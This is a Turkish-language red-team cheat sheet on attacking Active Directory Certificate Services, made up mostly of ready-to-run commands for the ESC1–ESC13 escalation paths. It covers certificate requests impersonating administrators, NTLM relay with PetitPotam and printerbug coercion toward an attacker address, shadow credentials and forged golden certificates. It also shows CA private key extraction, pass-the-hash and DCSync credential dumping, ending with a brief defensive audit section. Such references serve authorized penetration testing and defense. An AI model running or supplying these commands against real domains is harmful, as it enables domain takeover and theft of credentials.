# İlk Olarak Keşif (Enumeration)
```bash
certipy-ad find \
    -u attacker@certificate.local \
    -p 'sako2005!' \
    -dc-ip 192.168.0.150 \
    -vulnerable -stdout > result
```

---

# AD CS Sızma Testi Hızlı Başvuru Rehberi (Cheat Sheet)

> Active Directory Certificate Services | Red Team Referansı

---

## İçindekiler

1. [Keşif (Enumeration)](#keşif-enumeration)
2. [ESC1 – Yanlış Yapılandırılmış Sertifika Şablonları](#esc1)
3. [ESC2 – Any Purpose EKU](#esc2)
4. [ESC3 – Enrollment Agent İstismarı](#esc3)
5. [ESC4 – Zafiyetli Şablon ACL Yapılandırması](#esc4)
6. [ESC5 – Zafiyetli PKI Nesnesi ACL Yapılandırması](#esc5)
7. [ESC6 – EDITF_ATTRIBUTESUBJECTALTNAME2](#esc6)
8. [ESC7 – Zafiyetli CA ACL Yapılandırması](#esc7)
9. [ESC8 – AD CS HTTP Uç Noktalarına NTLM Relay](#esc8)
10. [ESC9 / ESC10 – Güvenlik Uzantısı Yokluğu / Zayıf Eşleme](#esc9--esc10)
11. [ESC11 – IF_ENFORCEENCRYPTICERTREQUEST Devre Dışı](#esc11)
12. [ESC13 – OID Grup Bağlantısı İstismarı](#esc13)
13. [Sertifika Talebi ve İstismar](#sertifika-talebi-ve-istismar)
14. [Pass-the-Certificate / PKINIT](#pass-the-certificate--pkinit)
15. [Shadow Credentials](#shadow-credentials)
16. [Golden / Sahte (Forged) Sertifikalar](#golden--sahte-forged-sertifikalar)
17. [İstismar Sonrası (Post-Exploitation)](#istismar-sonrası-post-exploitation)
18. [Savunma Kontrolleri](#savunma-kontrolleri)

---

## Keşif (Enumeration)

```bash
# Certify – tüm AD CS bilgilerini listele (Windows)
Certify.exe find /vulnerable
Certify.exe find /vulnerable /currentuser

# Certipy – Linux üzerinden keşif
certipy find -u user@domain.local -p 'Password1' -dc-ip 10.10.10.10
certipy find -u user@domain.local -p 'Password1' -dc-ip 10.10.10.10 -vulnerable -stdout

# BloodHound entegrasyonu
certipy find -u user@domain.local -p 'Password1' -dc-ip 10.10.10.10 -bloodhound

# CA'ları listele
certutil -TCAInfo
certutil -dump

# PowerShell – PKI keşfi
Get-ADObject -SearchBase "CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" -Filter * -Properties *

# CA kayıt (enrollment) izinlerini kontrol et
Certify.exe cas
certipy find -u user@domain.local -p 'Pass' -dc-ip 10.10.10.10 -text -output cas
```

---

## ESC1

> Şablon, SAN (Subject Alternative Name) belirtilmesine + düşük yetkili kullanıcı tarafından sertifika talebine (enrollment) izin verir

```bash
# ESC1 şablonlarını bul (Certify)
Certify.exe find /vulnerable

# İsteğe bağlı SAN ile sertifika talep et (Certify)
Certify.exe request /ca:DC01\corp-DC01-CA /template:VulnTemplate /altname:administrator

# PEM formatını PFX'e dönüştür
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# SAN ile sertifika talep et (Certipy)
certipy req -u user@domain.local -p 'Password1' -dc-ip 10.10.10.10 \
  -ca 'corp-DC01-CA' -template 'VulnTemplate' -upn administrator@domain.local

# Sertifikayı kullanarak TGT al
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
```

---

## ESC2

> Şablon `Any Purpose` EKU içerir veya hiç EKU içermez (istemci kimlik doğrulaması dahil her amaçla kullanılabilir)

```bash
# ESC2 şablonlarını tespit et
certipy find -vulnerable -stdout | grep -A5 "ESC2"

# ESC2 şablonu için sertifika talep et
certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' -template 'VulnTemplate2' -dc-ip 10.10.10.10

# Elde edilen sertifikayı başka bir kullanıcı adına kayıt (enrollment) için kullan (ESC3 ile birleştirilerek)
Certify.exe request /ca:DC01\corp-CA /template:VulnTemplate2 /onbehalfof:domain\administrator /enrollcert:agent.pfx /enrollcertpw:Password1
```

---

## ESC3

> Şablon Certificate Request Agent EKU içerir; herhangi bir kullanıcı adına sertifika talebine izin verir

```bash
# Adım 1: Enrollment Agent sertifikası talep et
Certify.exe request /ca:DC01\corp-CA /template:EnrollmentAgentTemplate

# Adım 2: Agent sertifikasını kullanarak Domain Admin adına sertifika talep et
Certify.exe request /ca:DC01\corp-CA /template:User /onbehalfof:domain\administrator \
  /enrollcert:agent.pfx /enrollcertpw:pass

# Certipy – iki aşamalı ESC3
certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'EnrollmentAgent' -dc-ip 10.10.10.10

certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'User' -on-behalf-of 'domain\administrator' \
  -pfx user.pfx -dc-ip 10.10.10.10
```

---

## ESC4

> Düşük yetkili kullanıcı bir şablon üzerinde yazma yetkisine (WriteDacl, WriteOwner, WriteProperty) sahiptir

```bash
# Şablon ACL'lerini kontrol et
Certify.exe find /vulnerable

# WriteOwner/WriteDacl ile: kayıt (enrollment) hakları ekle ve SAN'ı etkinleştir (Certipy)
certipy template -u user@domain.local -p 'Pass' -dc-ip 10.10.10.10 \
  -template 'VulnTemplate' -save-old

# SAN'a izin verecek şekilde şablonu düzenle
certipy template -u user@domain.local -p 'Pass' -dc-ip 10.10.10.10 \
  -template 'VulnTemplate' -configuration 'msPKI-Certificate-Name-Flag=1'

# Yönetici olarak sertifika talep et
certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'VulnTemplate' -upn administrator@domain.local -dc-ip 10.10.10.10

# Şablonu orijinal haline geri döndür
certipy template -u user@domain.local -p 'Pass' -dc-ip 10.10.10.10 \
  -template 'VulnTemplate' -configuration @VulnTemplate.json
```

---

## ESC5

> Tehlikeli ACL'lere sahip CA dışı AD nesneleri (CA sunucusu bilgisayar nesnesi, RPC/DCOM vb.)

```powershell
# BloodHound ile keşif – PKI nesnelerindeki ACL'lere bak
# Özel Cypher sorgusu:
# MATCH p=(n)-[r:GenericAll|WriteDacl|WriteOwner]->(m:Domain) WHERE m.name =~ ".*CA.*" RETURN p

# CA nesnesindeki ACL'yi kontrol et
Get-ACL "AD:CN=corp-CA,CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local"

# CA bilgisayar nesnesinde GenericAll varsa – makineyi ele geçir, ardından ESC7'yi istismar et
```

---

## ESC6

> CA üzerinde `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağı ayarlıdır; HERHANGİ BİR talepte SAN belirtilmesine izin verir

```bash
# CA bayraklarını kontrol et (Windows)
certutil -config "DC01\corp-CA" -getreg policy\EditFlags

# Certify ile kontrol et
Certify.exe find /vulnerable

# Herhangi bir şablona karşı SAN ile sertifika talep et
Certify.exe request /ca:DC01\corp-CA /template:User /altname:administrator

# Certipy
certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'User' -upn administrator@domain.local -dc-ip 10.10.10.10
```

---

## ESC7

> Kullanıcının CA üzerinde `ManageCA` veya `ManageCertificates` hakları vardır

```bash
# CA ACL'lerini kontrol et
Certify.exe cas

# ManageCA ile – PSPKI üzerinden SAN bayrağını (ESC6) etkinleştir
Import-Module PSPKI
$ca = Get-CertificationAuthority -ComputerName DC01
$ca | Get-CASecurityDescriptor
Enable-PolicyModuleFlag -CertificationAuthority $ca -Flag EDITF_ATTRIBUTESUBJECTALTNAME2

# ManageCertificates ile – bekleyen talepleri onayla
Certify.exe cas /ca:DC01\corp-CA
certutil -resubmit <RequestID>

# Certipy – officer rolü ekle, ardından başarısız/bekleyen sertifikayı onayla
certipy ca -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -add-officer user -dc-ip 10.10.10.10

certipy ca -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -issue-request <ID> -dc-ip 10.10.10.10

certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -retrieve <ID> -dc-ip 10.10.10.10
```

---

## ESC8

> NTLM relay saldırısına açık AD CS HTTP kayıt (enrollment) uç noktası (HTTPS yok / EPA yok)

```bash
# Web enrollment'ın etkin olup olmadığını kontrol et
certipy find -u user@domain.local -p 'Pass' -dc-ip 10.10.10.10 -stdout | grep "Web Enrollment"
curl -k http://CA-Server/certsrv/

# AD CS'ye NTLM relay kur (impacket)
impacket-ntlmrelayx -t http://CA-Server/certsrv/certfnsh.asp \
  --adcs --template 'DomainController' -smb2support

# DC'den kimlik doğrulaması tetikle (Printerbug / PetitPotam)
python3 PetitPotam.py -u user -p 'Pass' <attacker-IP> <DC-IP>
python3 printerbug.py domain/user:'Pass'@<DC-IP> <attacker-IP>

# Certipy relay (hepsi bir arada)
certipy relay -ca CA-Server -template 'DomainController'
# Ardından DC üzerinde coerce tetikle
```

---

## ESC9 / ESC10

> Güvenlik uzantısı yokluğu (szOID_NTDS_CA_SECURITY_EXT) / zayıf sertifika eşlemesi (StrongCertificateBindingEnforcement=0)

```bash
# ESC9: msPKI-Enrollment-Flag, CT_FLAG_NO_SECURITY_EXTENSION içerir
certipy find -vulnerable -stdout | grep "ESC9"

# Bir kullanıcı üzerinde GenericWrite yetkin varsa – UPN'yi hedef yöneticiye değiştir, sertifika talep et, UPN'yi geri yükle
certipy account update -u user@domain.local -p 'Pass' -user victim \
  -upn administrator -dc-ip 10.10.10.10

certipy req -u victim@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'VulnTemplate' -dc-ip 10.10.10.10

certipy account update -u user@domain.local -p 'Pass' -user victim \
  -upn victim@domain.local -dc-ip 10.10.10.10

certipy auth -pfx administrator.pfx -domain domain.local -dc-ip 10.10.10.10
```

---

## ESC11

> CA, RPC için şifrelemeyi zorunlu kılmaz (IF_ENFORCEENCRYPTICERTREQUEST devre dışı) → RPC relay

```bash
# Bayrağı kontrol et
certutil -config "DC01\corp-CA" -getreg CA\InterfaceFlags

# RPC sertifika taleplerini relay et
certipy relay -ca CA-Server -template 'DomainController' -target rpc

# Coerce tetikle
python3 PetitPotam.py -u user -p 'Pass' <attacker-IP> <DC-IP>
```

---

## ESC13

> Sertifika şablonu bir OID grubuna bağlıdır – kimlik doğrulama grup üyeliği kazandırır

```bash
# OID grup bağlantısı olan şablonları bul
certipy find -vulnerable -stdout | grep "ESC13"

# Sertifika talep et (kimlik doğrulamada bağlı gruba üyelik kazandırır)
certipy req -u user@domain.local -p 'Pass' -ca 'corp-CA' \
  -template 'VulnTemplate' -dc-ip 10.10.10.10

certipy auth -pfx user.pfx -domain domain.local -dc-ip 10.10.10.10
```

---

## Sertifika Talebi ve İstismar

```bash
# certreq üzerinden sertifika talep et (Windows)
certreq -new request.inf cert.csr
certreq -submit -config "DC01\corp-CA" cert.csr cert.cer
certreq -accept cert.cer

# Windows sertifika deposundan mevcut sertifikayı dışa aktar
certutil -exportPFX -p "password" My <Thumbprint> out.pfx

# Kişisel sertifikaları listele
certutil -store My
Get-ChildItem Cert:\CurrentUser\My
Get-ChildItem Cert:\LocalMachine\My

# Formatları dönüştür
openssl pkcs12 -in cert.pfx -out cert.pem -nodes
openssl pkcs12 -export -in cert.pem -out cert.pfx
certipy cert -pfx cert.pfx -nokey -out cert.crt
certipy cert -pfx cert.pfx -nocert -out cert.key
```

---

## Pass-the-Certificate / PKINIT

```bash
# Rubeus – sertifika ile TGT talep et (Windows)
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /password:pfxpass /ptt
Rubeus.exe asktgt /user:administrator /certificate:cert.pfx /password:pfxpass /getcredentials /show

# Certipy – TGT + NTLM hash al
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -domain domain.local -username administrator -dc-ip 10.10.10.10

# Elde edilen NTLM ile Pass-the-Hash
impacket-psexec -hashes :aad3b435b51404eeaad3b435b51404ee:ntlmhash administrator@DC-IP
impacket-wmiexec domain/administrator@DC-IP -hashes :ntlmhash

# pfx ile PKINIT (impacket)
impacket-getTGT domain.local/administrator -pfx-file administrator.pfx
export KRB5CCNAME=administrator.ccache
impacket-psexec -k -no-pass domain.local/administrator@DC-IP
```

---

## Shadow Credentials

> Anahtar eklemek için msDS-KeyCredentialLink özniteliğini istismar et – ardından PKINIT kullan

```bash
# Whisker (Windows) – shadow credential ekle
Whisker.exe add /target:DC01$ /domain:domain.local /dc:DC01.domain.local
Whisker.exe list /target:DC01$
Whisker.exe remove /target:DC01$ /domain:domain.local /dc:DC01.domain.local /guid:<GUID>

# Certipy shadow (Linux)
certipy shadow auto -u user@domain.local -p 'Pass' -account 'DC01$' -dc-ip 10.10.10.10
certipy shadow add -u user@domain.local -p 'Pass' -account 'DC01$' -dc-ip 10.10.10.10
certipy shadow list -u user@domain.local -p 'Pass' -account 'DC01$' -dc-ip 10.10.10.10
certipy shadow remove -u user@domain.local -p 'Pass' -account 'DC01$' -device-id <GUID> -dc-ip 10.10.10.10

# pyWhisker (Linux)
python3 pywhisker.py -d domain.local -u user -p 'Pass' --target DC01$ --action add
python3 pywhisker.py -d domain.local -u user -p 'Pass' --target DC01$ --action list
```

---

## Golden / Sahte (Forged) Sertifikalar

> CA özel anahtarı gerektirir (domain kalıcılığı)

```bash
# CA özel anahtarını çıkar (CA sunucusunda – DA/yerel yönetici gerektirir)
SharpDPAPI.exe certificates /machine
Mimikatz: crypto::capi  +  crypto::certificates /systemstore:local_machine /store:my /export
certipy ca -backup -u administrator@domain.local -p 'Pass' -ca 'corp-CA' -dc-ip 10.10.10.10

# CA anahtarı ile sahte sertifika oluştur (Certipy)
certipy forge -ca-pfx corp-CA.pfx -upn administrator@domain.local -subject 'CN=Administrator'

# ForgeCert ile sahte sertifika oluştur (Windows)
ForgeCert.exe --CaCertPath corp-CA.pfx --CaCertPassword '' \
  --Subject 'CN=User' --SubjectAltName administrator@domain.local \
  --NewCertPath admin.pfx --NewCertPassword 'pass'

# Sahte sertifika ile kimlik doğrulaması yap
certipy auth -pfx administrator.pfx -domain domain.local -dc-ip 10.10.10.10
Rubeus.exe asktgt /user:administrator /certificate:admin.pfx /password:pass /ptt
```

---

## İstismar Sonrası (Post-Exploitation)

```bash
# Elde edilen DA kimlik bilgileriyle DCSync
impacket-secretsdump domain.local/administrator@DC-IP -hashes :ntlmhash
impacket-secretsdump -k -no-pass domain.local/administrator@DC-IP

# Bir makinedeki tüm sertifikaları dök (SharpDPAPI)
SharpDPAPI.exe certificates
SharpDPAPI.exe certificates /machine

# Sertifika depolarını uzaktan listele
Certify.exe find /domain:domain.local

# CRL ve OCSP kontrolü
certutil -URL cert.cer
certutil -verify -urlfetch cert.cer

# Sertifika ile kalıcılık sağla (şablon izin veriyorsa süresi dolmayan)
Rubeus.exe asktgt /user:krbtgt /certificate:krbtgt.pfx /password:pass /ptt

# Verilen tüm sertifikaları bul (CA üzerinde)
certutil -view -restrict "Disposition=20" -out "CommonName,NotAfter,SubjectAltName,Template"
```

---

## Savunma Kontrolleri

```bash
# CA bayraklarını denetle
certutil -config "DC01\corp-CA" -getreg policy\EditFlags
certutil -config "DC01\corp-CA" -getreg CA\InterfaceFlags

# Web enrollment kontrolü (HTTPS + EPA zorunlu olmalı)
curl -k https://CA/certsrv/

# StrongCertificateBindingEnforcement (2 olmalı)
reg query "HKLM\SYSTEM\CurrentControlSet\Services\Kdc" /v StrongCertificateBindingEnforcement

# CertificateMappingMethods (0x4 içermemeli)
reg query "HKLM\SYSTEM\CurrentControlSet\Services\Kdc" /v CertificateMappingMethods

# Verilen sertifikaları listele – anomalileri incele
certutil -view -out "RequesterName,CommonName,SubjectAltName,NotBefore,NotAfter" > issued_certs.txt

# Şablon izinlerini kontrol et
Get-ADObject -SearchBase "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" -Filter * -Properties * | Select Name,nTSecurityDescriptor

# PSPKIAudit – otomatik sağlık kontrolü
Import-Module PSPKIAudit
Invoke-PKIAudit
```

---

## Hızlı Referans – ESC Özeti

| ESC | Koşul | Gereksinim |
|-----|-------|------------|
| ESC1 | Şablon SAN belirtilmesine + düşük yetkili kayda (enrollment) izin verir | Enroll izni |
| ESC2 | Any Purpose / EKU yok | Enroll izni |
| ESC3 | Enrollment Agent EKU | Enroll izni |
| ESC4 | Şablon üzerinde yazma ACL'si | WriteDacl / WriteProperty |
| ESC5 | PKI nesneleri üzerinde yazma ACL'si | CA nesnesinde GenericAll |
| ESC6 | CA üzerinde `EDITF_ATTRIBUTESUBJECTALTNAME2` | Herhangi bir şablona Enroll |
| ESC7 | ManageCA / ManageCertificates hakları | CA officer hakları |
| ESC8 | HTTP kayıt (enrollment) + NTLM relay | Ağ konumu |
| ESC9 | Güvenlik uzantısı yok + GenericWrite | Hesap üzerinde GenericWrite |
| ESC10 | Zayıf sertifika eşlemesi + GenericWrite | Hesap üzerinde GenericWrite |
| ESC11 | RPC şifrelenmemiş → relay | Ağ konumu |
| ESC13 | Şablonda OID grup bağlantısı | Enroll izni |

---

## Temel Araçlar

| Araç | Platform | Amaç |
|------|----------|------|
| [Certify](https://github.com/GhostPack/Certify) | Windows | Sertifika keşfi ve talebi |
| [Certipy](https://github.com/ly4k/Certipy) | Linux | Tam kapsamlı AD CS saldırı aracı |
| [Rubeus](https://github.com/GhostPack/Rubeus) | Windows | PKINIT / TGT talepleri |
| [impacket-ntlmrelayx](https://github.com/fortra/impacket) | Linux | certsrv'ye NTLM relay |
| [Whisker](https://github.com/eladshamir/Whisker) | Windows | Shadow Credentials |
| [pyWhisker](https://github.com/ShutdownRepo/pywhisker) | Linux | Shadow Credentials |
| [ForgeCert](https://github.com/GhostPack/ForgeCert) | Windows | CA anahtarı ile sahte sertifika oluşturma |
| [PSPKIAudit](https://github.com/GhostPack/PSPKIAudit) | Windows | PKI sağlık denetimi |
| [PetitPotam](https://github.com/topotam/PetitPotam) | Linux | DC kimlik doğrulamasını zorlama (coerce) |

---

*Kaynaklar: [Certified Pre-Owned (SpecterOps)](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf) | [Certipy Blog](https://research.ifcr.dk/)*
